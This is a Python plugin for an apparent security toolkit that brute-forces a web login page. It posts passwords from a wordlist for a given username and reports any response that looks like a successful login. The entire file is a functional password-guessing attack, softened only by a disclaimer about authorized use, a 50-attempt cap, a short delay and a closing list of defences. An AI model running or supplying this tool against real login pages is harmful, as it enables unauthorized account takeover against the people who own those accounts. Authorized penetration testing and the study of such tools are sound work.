"""Login Brute-Forcer plugin (offense — authorized auditing only)."""
import time
import os

NAME = "Login Brute-Forcer"
CATEGORY = "Offense"
DESCRIPTION = "Audits a login page with a password wordlist. ONLY use against systems you own or have written permission to test."

FIELDS = [
    {"name": "url", "label": "Login URL", "type": "text", "default": "http://"},
    {"name": "username", "label": "Username", "type": "text"},
    {"name": "wordlist", "label": "Wordlist file", "type": "file"},
    {"name": "success_text", "label": "Success indicator (optional)", "type": "text"},
]


def run(url, username, wordlist, success_text):
    if not url or not username or not wordlist:
        return "Error: URL, username, and wordlist are required."

    try:
        import requests
    except ImportError:
        return "Error: requests library required. pip install requests"

    if not os.path.isfile(wordlist):
        return "Error: wordlist file not found."

    try:
        with open(wordlist, "r", errors="ignore") as f:
            passwords = [ln.strip() for ln in f if ln.strip()]
    except Exception as e:
        return f"Error reading wordlist: {e}"

    lines = [f"Auditing {url} as {username} with {len(passwords)} passwords...\n"]
    for i, pwd in enumerate(passwords[:50]):  # limit for safety
        try:
            data = {"username": username, "password": pwd, "user": username, "pass": pwd}
            resp = requests.post(url, data=data, timeout=5, allow_redirects=False)
            body = resp.text.lower()
            if success_text and success_text.lower() in body:
                return "\n".join(lines) + f"\nPossible success with: {pwd}"
            if resp.status_code in (200, 302) and "invalid" not in body and "fail" not in body and "error" not in body:
                return "\n".join(lines) + f"\nPossible success (HTTP {resp.status_code}) with: {pwd}"
            lines.append(f"Tried {i+1}: {pwd[:12]}...")
            time.sleep(0.3)
        except Exception as e:
            return "\n".join(lines) + f"\nRequest failed: {e}"

    return "\n".join(lines) + "\nNo successful login found in tested passwords.\nDefense: lockouts, CAPTCHA, rate limiting, MFA."
